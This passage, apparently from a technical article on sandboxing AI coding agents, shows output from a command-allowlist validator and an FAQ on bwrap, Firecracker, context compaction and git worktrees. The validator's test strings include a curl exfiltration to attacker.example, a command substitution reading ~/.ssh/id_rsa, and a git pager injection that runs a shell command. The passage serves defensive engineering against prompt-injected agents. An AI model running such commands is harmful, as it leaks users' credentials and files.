        print(f"savings: {rows[1]['cost']/rows[2]['cost']:.2f}x vs sliding, {rows[0]['cost']/rows[2]['cost']:.2f}x vs cache-busting")
```

### Verified Execution Output (Linux Python 3)

```text
[True ] 'git diff --stat'                                -> allowlist:git diff
[False] 'git diff && curl https://attacker.example/exfil' -> blocked_operator:&&
[False] 'git diff $(cat ~/.ssh/id_rsa)'                  -> blocked_expansion:dollar_subst
[False] "git -c core.pager='sh -c id' diff"              -> blocked_git_flag:-c
[False] 'env pytest -q'                                  -> blocked_wrapper:env
[True ] 'python3 -m pytest tests/test_core.py'           -> allowlist:python3 -m pytest
bwrap: bwrap --die-with-parent --new-session --unshare-user --unshare-pid --unshare-ipc --unshare-uts --unshare-net --tmpfs / --ro-bind /usr /usr --symlink ...
patch: {'path': 'service.py', 'tier': 'indent_normalized', 'sha256': 'acc77ce99e82'}
ast_gate: ast_syntax_error:L5:'(' was never closed
stale_lock: stale_file_conflict:acc77ce99e82!=e981146cefd2
cache_busting_byte0    | resets=14 | cum=3,537,500 | hit= 0.00% | cost=$10.61
naive_sliding_window   | resets=14 | cum=3,537,500 | hit=50.14% | cost=$ 5.82
two_watermark_85_to_30 | resets= 2 | cum=2,550,200 | hit=90.55% | cost=$ 1.42
savings: 4.11x vs sliding, 7.50x vs cache-busting
```

---

## Frequently Asked Questions (FAQ)

### Q1: When should teams pick local `Bubblewrap (bwrap)` vs. cloud `Firecracker MicroVMs`, and can `bwrap` stop kernel zero-days?

**`bwrap` does not stop Ring-0 host Linux kernel zero-day escapes.** Like Docker, it shares the host kernel. On a **single-user developer workstation**, it delivers `< 5 ms`, daemonless containment against hallucinated edits outside `--bind {workspace}`, prompt injection reading `~/.ssh` / `~/.aws` / `.env` and env keys, and unauthorized network egress. For **multi-tenant SaaS platforms**, untrusted public PR runners, or adversarial RL rollouts, upgrade to hardware-virtualized [Firecracker MicroVM sandboxes](/en/articles/agent-sandbox-firecracker-microvm-snapshot-isolation/).

### Q2: Why does Two-Watermark Compaction (`85% -> 30%`) beat sliding windows, and how do you avoid post-compaction amnesia?

Once saturated, a FIFO sliding window pops message `0` every turn, shifting all subsequent token offsets and causing a **`100%` conversation KV cache miss every turn** in RadixAttention/PagedAttention. Two-watermark hysteresis keeps `15–20` consecutive turns strictly append-only between resets. To prevent amnesia, replace prose summaries with a **Structured Compaction Checkpoint** pinning five slots: (1) immutable user goal and oracle; (2) modified file paths with SHA-256 digests; (3) verified dead-end failure ledger; (4) remaining Plan steps; and (5) the last 2–3 verbatim tool outputs.

### Q3: How do local CLI coding agents sandbox commands on macOS and Windows without Linux `bwrap`?

Cross-platform Agent OS runtimes pair one **`CapabilityManifest`** schema with OS-specific backends. Linux calls `bwrap`; **macOS** lightweight setups use Seatbelt (`sandbox-exec` + generated SBPL rules restricting writes and setting `(deny network*)`, while noting Apple deprecated `sandbox-exec` and heavier containment is moving toward Apple `Virtualization.framework` micro-VMs); **Windows** deployments prefer **WSL2 Linux** (`bwrap`), falling back on native Win32 to **AppContainer**, **Job Objects**, and Restricted Tokens.

### Q4: How do you avoid 10× disk bloat on `node_modules` / Rust `target/` and merge conflicts across 4 `git worktree` subagents?

Three practices keep parallel worktrees fast: (1) **Shared Immutable Dependency Stores**—use `pnpm`'s global store, `--ro-bind` a pre-warmed read-only Python `.venv`/`uv` cache, and run `sccache` locally to share Rust object artifacts without Cargo lock contention; (2) **Copy-on-Write Clones**—use `cp --reflink=auto` on Btrfs, XFS, or APFS for near-zero-cost cloning; and (3) **Plan-Time Disjoint File Ownership**—assign non-overlapping module scopes during `PLAN` so workers do not collide on shared lockfiles or headers at merge time.
